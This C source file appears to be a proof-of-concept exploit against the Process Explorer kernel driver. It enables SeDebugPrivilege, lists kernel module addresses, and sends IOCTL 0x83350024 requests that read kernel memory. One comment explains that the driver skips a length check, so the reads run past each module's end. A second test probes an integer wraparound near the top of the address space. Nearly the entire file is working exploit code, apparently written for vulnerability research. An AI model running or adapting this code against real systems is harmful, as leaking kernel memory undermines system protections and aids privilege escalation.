#include <Windows.h>
#include <winternl.h>
#include <stdio.h>
#include <stdint.h>

#include "Header.h"
#include "Prototype.h"





int main()
{
    printf("\n============================================================\n");
    printf(" ProcExp IOCTL 0x83350024 Kernel Memory Read\n");
    printf("============================================================\n");


    // SeDebugPrivilege Enable
    if (!EnableSeDebug()) {
        printf("\n");
        printf("[-] SeDebugPrivilege could not be enabled.\n");
        printf("[-] Continuing anyway to test device access.\n");
    }


    // Open Device Driver
    printf("\n[*] Opening device: %ws\n", DEVICE_PATH);
    HANDLE hDevice = CreateFileW(DEVICE_PATH, GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    if (hDevice == INVALID_HANDLE_VALUE) {
        PrintLastError("CreateFileA(PROCEXP152)");
        printf("\n[!] The driver/device could not be opened.\n");
        return 1;
    }
    printf("[+] Device opened successfully.\n");
    printf("[+] Device handle = %p\n", hDevice);


    // Open Thread Handle
    DWORD currentTID = GetCurrentThreadId();
    printf("\n[+] Current TID = %lu\n", currentTID);

    HANDLE hThread = OpenThread(THREAD_QUERY_LIMITED_INFORMATION, FALSE, currentTID);
    if (!hThread) {
        PrintLastError("OpenThread");
        CloseHandle(hDevice);
        return 1;
    }
    printf("[+] Thread handle = %p\n\n", hThread);


    // Enum Kernel Modules
    if (!GetKernelImageInfo(hThread, hDevice)) {
        printf("\n[-] GetKernelImageInfo Error...\n");
        CloseHandle(hThread);
        CloseHandle(hDevice);
        return 1;
    }

    if (!TestKernelStackWraparound(hDevice, hThread)) {
        printf("\n[-] TestKernelStackWraparound Error...\n");
        CloseHandle(hThread);
        CloseHandle(hDevice);
        return 1;
    }

    CloseHandle(hThread);
    CloseHandle(hDevice);

    printf("============================================================\n");
    printf("[+] Tests completed.\n");
    printf("============================================================\n");

    return 0;
}

//
// SeDebugPrivilege Enable
//
static BOOL EnableSeDebug()
{
    HANDLE hToken = NULL;
    LUID luid;
    TOKEN_PRIVILEGES tp;

    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hToken)) {
        PrintLastError("OpenProcessToken");
        return FALSE;
    }


    if (!LookupPrivilegeValueA(NULL, "SeDebugPrivilege", &luid)) {
        PrintLastError("LookupPrivilegeValueA");
        CloseHandle(hToken);
        return FALSE;
    }


    ZeroMemory(&tp, sizeof(tp));

    tp.PrivilegeCount = 1;
    tp.Privileges[0].Luid = luid;
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;

    SetLastError(ERROR_SUCCESS);

    if (!AdjustTokenPrivileges(hToken, FALSE, &tp, sizeof(tp), NULL, NULL)) {
        PrintLastError("AdjustTokenPrivileges");
        CloseHandle(hToken);
        return FALSE;
    }

    DWORD err = GetLastError();

    CloseHandle(hToken);

    if (err == ERROR_NOT_ALL_ASSIGNED) {
        printf("[-] SeDebugPrivilege error ERROR_NOT_ALL_ASSIGNED\n");
        return FALSE;
    }

    printf("[+] SeDebugPrivilege enabled.\n");
    return TRUE;
}


//
// Error Lookup
//
static void PrintLastError(const char* where)
{
    DWORD err = GetLastError();
    char* msg = NULL;

    FormatMessageA(FORMAT_MESSAGE_ALLOCATE_BUFFER | FORMAT_MESSAGE_FROM_SYSTEM | FORMAT_MESSAGE_IGNORE_INSERTS,
        NULL,
        err,
        0,
        (LPSTR)&msg,
        0,
        NULL);

    if (msg) {
        printf("[-] %s failed: %lu (%s)\n", where, err, msg);
        LocalFree(msg);
    }
    else {
        printf("[-] %s failed: %lu\n", where, err);
    }
}


//
// Get All Kernel Image Addersses
//
static BOOL GetKernelImageInfo(
    HANDLE hThread,
    HANDLE hDevice
)
{
    HMODULE hNtdll = GetModuleHandleW(L"ntdll.dll");
    if (!hNtdll) {
        PrintLastError("GetModuleHandleA(ntdll.dll)");
        return FALSE;
    }

    pNtQuerySystemInformation NtQuerySystemInformation = (pNtQuerySystemInformation)GetProcAddress(hNtdll, "NtQuerySystemInformation");
    if (!NtQuerySystemInformation) {
        PrintLastError("GetProcAddress(NtQuerySystemInformation)");
        return FALSE;
    }

    NTSTATUS status;
    PSYSTEM_MODULE_INFORMATION buffer = NULL;
    ULONG bufferSize = 0;
    ULONG returnLength = 0;

    if (buffer)
        HeapFree(GetProcessHeap(), 0, buffer);

    do {
        bufferSize += 0x10000;
        buffer = (PSYSTEM_MODULE_INFORMATION)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, bufferSize);
        if (!buffer) {
            PrintLastError("HeapAlloc(GetProcessHeap())");
            return FALSE;
        }

        status = NtQuerySystemInformation((SYSTEM_INFORMATION_CLASS)11, buffer, bufferSize, &returnLength);

    } while (status == STATUS_INFO_LENGTH_MISMATCH);


    PVOID imageBase = 0;
    ULONG imageSize = 0;

    if (status == ERROR_SUCCESS) {
        printf("[+] Number of modules: %lu\n\n", buffer->NumberOfModules);

        for (ULONG i = 0; i < buffer->NumberOfModules; i++) {
            PSYSTEM_MODULE_INFORMATION_ENTRY moduleInfo = &buffer->Modules[i];

            imageBase = moduleInfo->ImageBase;
            imageSize = moduleInfo->ImageSize;

            uint64_t imageEnd = (uint64_t)(uintptr_t)imageBase + (uint64_t)imageSize;

            printf("================================================================================================\n");
            printf("    [%lu] Base=%p Size=0x%08lx End=0x%08lx Path=%s\n", i, imageBase, imageSize, imageEnd, moduleInfo->FullPathName);
            printf("================================================================================================\n");

            LocationMemoryRead(hDevice, hThread, (uint64_t)(uintptr_t)imageBase, imageEnd, imageSize);
        }
    }

    HeapFree(GetProcessHeap(), 0, buffer);
    return TRUE;
}


//
// Location different type
//
void LocationMemoryRead(
    HANDLE hDevice,
    HANDLE hThread,
    uint64_t imageBaseAddress,
    uint64_t imageEndAddress,
    ULONG imageSize
)
{

    KernelMemoryRead(hDevice, hThread, imageBaseAddress, 0x2, "T1 -> Read MZ Header");
    KernelMemoryRead(hDevice, hThread, imageBaseAddress + 0x1000, 0x40, "T2 -> imageBaseAddress + 0x1000");

    if (imageSize >= 0x20)
        KernelMemoryRead(hDevice, hThread, imageEndAddress - 0x20, 0x20, "T3 -> imageEndAddress - 0x20");

    // It is expected to return zero.
    KernelMemoryRead(hDevice, hThread, imageEndAddress, 0x20, "T4 -> End Address"); // It is expected to return zero.
    KernelMemoryRead(hDevice, hThread, imageEndAddress + 0x20, 0x40, "T5 -> imageEndAddress + 0x20");

    /*
    As a general rule, the value of this field should only return up to imageEndAddress,
    but since the driver does not check the length, we are exceeding the allowed address for reading.
    We read 0x90 bytes that we shouldn't read. This field proves the vulnerability.
    */
    if (imageSize >= 0x20)
        KernelMemoryRead(hDevice, hThread, imageEndAddress - 0x10, 0x100, "T6 -> (imageEndAddress - 0x10) Last 0x100 bytes, Image range exit");

    printf("\n");
    return;
}


//
// Thread Stack Wraparound
//
static BOOL TestKernelStackWraparound(
    HANDLE hDevice,
    HANDLE hThread
)
{
    const uint64_t source = UINT64_MAX - UINT64_C(0xF); // 0xFFFFFFFFFFFFFFF0
    const DWORD controlLength = 0x08;                  // No wrap
    const DWORD wrapLength = 0x20;                     // Wraps to 0x10
    const uint64_t controlEnd = source + (uint64_t)controlLength;
    const uint64_t wrappedEnd = source + (uint64_t)wrapLength;

    printf("\n============================================================\n");
    printf(" Kernel Stack Integer Wraparound - EXPERIMENTAL\n");
    printf("============================================================\n\n");

    printf("[*] Source address       : 0x%016llX\n", (unsigned long long)source);
    printf("[*] Control end (no wrap): 0x%016llX (Length=0x%lX)\n", (unsigned long long)controlEnd, (unsigned long)controlLength);
    printf("[*] Wrapped end          : 0x%016llX (Length=0x%lX)\n", (unsigned long long)wrappedEnd, (unsigned long)wrapLength);

    if (controlEnd < source || wrappedEnd >= source) {
        printf("[-] Unexpected local arithmetic result; skipping IOCTL tests.\n");
        return FALSE;
    }

    printf("\n[*] T7: Negative control: the final address stays high,\n");
    KernelMemoryRead(hDevice, hThread, source, controlLength, "T7 -> Stack validation control (no integer wraparound)");


    printf("\n[*] T8: The same source address, but the final address wraps to 0x10.\n");
    KernelMemoryRead(hDevice, hThread, source, wrapLength, "T8 -> Kernel Stack integer wraparound candidate");

    return TRUE;
}


//
// Kernel Memory Address Read
//
static BOOL KernelMemoryRead(
    HANDLE hDevice,
    HANDLE hThread,
    uint64_t address,
    DWORD length,
    const char* testName
)
{
    printf("\n[TEST] %s\n", testName);

    printf("[*] Address : 0x%016llX\n", (unsigned long long)address);
    printf("[*] Length  : 0x%lX (%lu)\n", length, length);
    printf("[*] Thread  : %p\n", hThread);

    DEVICE_INPUT_BUFFER input = { 0 };
    input.ThreadHandle = (uint64_t)(uintptr_t)hThread;
    input.Address = address;


    SIZE_T allocSize = length ? (SIZE_T)length : 1;
    BYTE* output = NULL;

    __try {
        output = (BYTE*)HeapAlloc(GetProcessHeap(), HEAP_GENERATE_EXCEPTIONS, allocSize);
        if (!output) {
            printf("[-] HeapAlloc returned NULL\n");
            return FALSE;
        }
        memset(output, 0x99, allocSize);
    }

    __except (EXCEPTION_EXECUTE_HANDLER) {
        DWORD exceptionCode = GetExceptionCode();
        printf("[-] HeapAlloc exception: 0x%08lX\n", exceptionCode);

        switch (exceptionCode) {
        case STATUS_NO_MEMORY:
            printf("[-] STATUS_NO_MEMORY\n");
            break;

        case STATUS_ACCESS_VIOLATION:
            printf("[-] STATUS_ACCESS_VIOLATION\n");
            break;

        default:
            printf("[-] Unknown exception\n");
            break;
        }

        return FALSE;
    }

    DWORD bytesReturned = 0;
    printf("[*] Calling DeviceIoControl...\n");
    BOOL ok = DeviceIoControl(hDevice, IOCTL_H4_READ, &input, sizeof(input), output, length, &bytesReturned, NULL);
    printf("[*] DeviceIoControl: %s\n", ok ? "SUCCESS" : "FAIL");
    printf("[*] Bytes returned: %lu\n", bytesReturned);

    if (!ok)
        printf("[-] GetLastError = %lu\n", GetLastError());

    if (ok && bytesReturned) {
        printf("[+] Data:\n");

        for (DWORD i = 0; i < bytesReturned; i += 16) {
            printf("%016llX  ", (unsigned long long)(address + i));

            DWORD rowLength = bytesReturned - i;

            if (rowLength > 16)
                rowLength = 16;

            for (DWORD j = 0; j < 16; j++) {

                if (j < rowLength)
                    printf("%02X", output[i + j]);
                else
                    printf("  ");

                if (j == 7)
                    printf("-");
                else
                    printf(" ");
            }

            printf("\n");
        }
        printf("\n");
    }

    HeapFree(GetProcessHeap(), 0, output);
    return ok;
}


